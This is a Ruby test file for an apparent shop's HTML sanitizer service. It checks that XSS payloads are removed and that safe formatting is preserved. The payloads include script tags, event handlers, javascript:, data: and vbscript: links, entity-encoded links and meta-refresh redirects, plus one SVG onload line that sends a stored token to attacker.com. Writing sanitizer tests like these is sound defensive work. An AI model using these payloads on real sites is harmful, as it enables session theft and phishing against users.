# test/services/html_sanitizer_service_test.rb
# frozen_string_literal: true

require "test_helper"

class HtmlSanitizerServiceTest < ActiveSupport::TestCase
  # 1. Script Tag and Code Execution Stripping
  test "strips script tags and inner JavaScript completely" do
    payload = '<p>Fresh Cotton T-Shirt</p><script>alert("XSS")</script>'
    sanitized = HtmlSanitizerService.sanitize(payload)

    assert_no_match(/script/i, sanitized)
    assert_no_match(/alert/i, sanitized)
    assert_includes sanitized, "<p>Fresh Cotton T-Shirt</p>"
  end

  test "strips nested and malformed script tags" do
    payload = "<p>Description</p><script><script>alert(1)</script></script>"
    sanitized = HtmlSanitizerService.sanitize(payload)

    assert_no_match(/<script/i, sanitized)
    assert_no_match(/alert/i, sanitized)
    assert_includes sanitized, "<p>Description</p>"
  end

  # 2. Event Handler Payloads
  test "strips on* event handlers from all elements" do
    payloads = [
      '<img src="x" onerror="alert(document.cookie)">',
      '<svg onload="fetch(\'https://attacker.com?t=\' + localStorage.getItem(\'token\'))">',
      '<body onload="alert(1)">',
      '<div onmouseover="alert(\'hover\')" onclick="doEvil()">Hover me</div>',
      '<a href="https://example.com" onfocus="evil()">Click</a>',
      '<input type="text" autofocus onfocus="alert(1)">',
    ]

    payloads.each do |payload|
      clean = HtmlSanitizerService.sanitize(payload)
      assert_no_match(/on\w+=/i, clean, "Failed to strip event handler in #{payload}")
      assert_no_match(/alert|fetch|doEvil|evil/i, clean, "Malicious code survived in #{payload}")
    end
  end

  # 3. Dangerous URL Schemes
  test "strips javascript: and data: and vbscript: URL schemes from links" do
    dangerous_links = [
      '<a href="javascript:alert(1)">Click for discount</a>',
      '<a href="javascript:void(0)" onclick="evil()">Click</a>',
      '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Free Gift</a>',
      '<a href="vbscript:msgbox(1)">VBScript</a>',
    ]

    dangerous_links.each do |link|
      clean = HtmlSanitizerService.sanitize(link)
      assert_no_match(/href=["']?(?:javascript|data|vbscript):/i, clean, "Failed to strip dangerous URI scheme in #{link}")
    end
  end

  test "strips protocol-relative URLs (e.g. //attacker.com and /\\attacker.com) from links" do
    protocol_relative = [
      '<a href="//attacker.com">Phishing 1</a>',
      '<a href="/\\\\attacker.com">Phishing 2</a>',
      '<a href="\\\\\\\\attacker.com">Phishing 3</a>',
      '<a href="//evil.com/login" target="_blank">Fake Login</a>',
    ]

    protocol_relative.each do |link|
      clean = HtmlSanitizerService.sanitize(link)
      assert_no_match(/href=/i, clean, "Failed to strip protocol-relative URL in #{link}")
    end
  end

  test "preserves legitimate safe URL schemes (http, https, mailto, tel)" do
    safe_links = '<p><a href="https://cartyshop.store">Store</a> <a href="mailto:support@cartyshop.store">Email</a> <a href="tel:+1234567890">Call</a></p>'
    clean = HtmlSanitizerService.sanitize(safe_links)

    assert_includes clean, 'href="https://cartyshop.store"'
    assert_includes clean, 'href="mailto:support@cartyshop.store"'
    assert_includes clean, 'href="tel:+1234567890"'
  end

  # 4. Target Blank Reverse Tabnabbing Mitigation
  test "enforces rel='noopener noreferrer' on links with target='_blank'" do
    input = '<a href="https://external.com" target="_blank">External Link</a>'
    clean = HtmlSanitizerService.sanitize(input)

    assert_includes clean, 'target="_blank"'
    assert_includes clean, 'rel="noopener noreferrer"'
  end

  test "preserves existing safe rel while adding noopener noreferrer" do
    input = '<a href="https://external.com" target="_blank" rel="nofollow">External Link</a>'
    clean = HtmlSanitizerService.sanitize(input)

    assert_includes clean, "nofollow"
    assert_includes clean, "noopener"
    assert_includes clean, "noreferrer"
  end

  # 5. Dangerous Elements (iframes, objects, embeds, styles)
  test "strips iframes, objects, embeds, and style blocks entirely" do
    dangerous_elements = [
      '<iframe src="https://evil.com/phishing"></iframe>',
      '<object data="evil.swf"></object>',
      '<embed src="evil.swf">',
      "<style>body { display: none; } p { color: red; }</style><p>Visible</p>",
      '<meta http-equiv="refresh" content="0;url=https://attacker.com">',
      '<base href="https://attacker.com/">',
    ]

    dangerous_elements.each do |element|
      clean = HtmlSanitizerService.sanitize(element)
      assert_no_match(/<iframe|<object|<embed|<style|<meta|<base/i, clean, "Failed to strip #{element}")
    end
  end

  # 6. Preservation of Legitimate Rich-Text Formatting
  test "preserves legitimate formatting elements and structure" do
    legitimate_html = <<~HTML
      <div class="product-description">
        <h2>Premium Quality Linen Shirt</h2>
        <p class="lead">Crafted from <strong>100% organic linen</strong>, designed for breathable comfort.</p>
        <ul>
          <li><strong>Material:</strong> 100% Breathable Organic Linen</li>
          <li><em>Fit:</em> Modern Regular Fit</li>
          <li>Pre-washed to prevent shrinking</li>
        </ul>
        <table>
          <thead>
            <tr><th>Size</th><th>Chest (in)</th></tr>
          </thead>
          <tbody>
            <tr><td>M</td><td>40</td></tr>
            <tr><td>L</td><td>42</td></tr>
          </tbody>
        </table>
        <p>Care instructions: Machine wash cold with similar colors. <br>Do not tumble dry.</p>
      </div>
    HTML

    clean = HtmlSanitizerService.sanitize(legitimate_html)

    assert_includes clean, "<h2>Premium Quality Linen Shirt</h2>"
    assert_includes clean, "<strong>100% organic linen</strong>"
    assert_includes clean, "<ul>"
    assert_includes clean, "<li>"
    assert_includes clean, "<em>Fit:</em>"
    assert_includes clean, "<table>"
    assert_includes clean, "<th>Chest (in)</th>"
    assert_includes clean, "<br>"
  end

  # 7. Entity-encoded dangerous URLs and malformed attribute contexts
  test "neutralizes entity-encoded dangerous URLs" do
    hex_link = '<a href="&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;alert(1)">Hex JS</a>'
    dec_link = '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">Dec JS</a>'

    assert_no_match(/href/i, HtmlSanitizerService.sanitize(hex_link))
    assert_no_match(/href/i, HtmlSanitizerService.sanitize(dec_link))
  end

  test "safely handles title attributes containing target=_blank without HTML quote mangling" do
    input = '<a title="target=&quot;_blank&quot;" href="https://example.com" target="_blank">Brand</a>'
    clean = HtmlSanitizerService.sanitize(input)

    assert_includes clean, 'href="https://example.com"'
    assert_includes clean, 'target="_blank"'
    assert_includes clean, 'rel="noopener noreferrer"'
    assert clean.include?("title='target=\"_blank\"'") || clean.include?('title="target=&quot;_blank&quot;"')
  end

  # 8. Plain-Text Stripper (strip_tags)
  test "strip_tags removes all markup and outputs clean squished text" do
    html = '<h2>Title</h2><p>Paragraph with <a href="https://example.com">link</a> and <script>alert(1)</script><strong>bold text</strong>.</p>'
    plain = HtmlSanitizerService.strip_tags(html)

    assert_equal "Title Paragraph with link and bold text.", plain
    assert_no_match(/<|>/, plain)
    assert_no_match(/alert/, plain)
  end
end
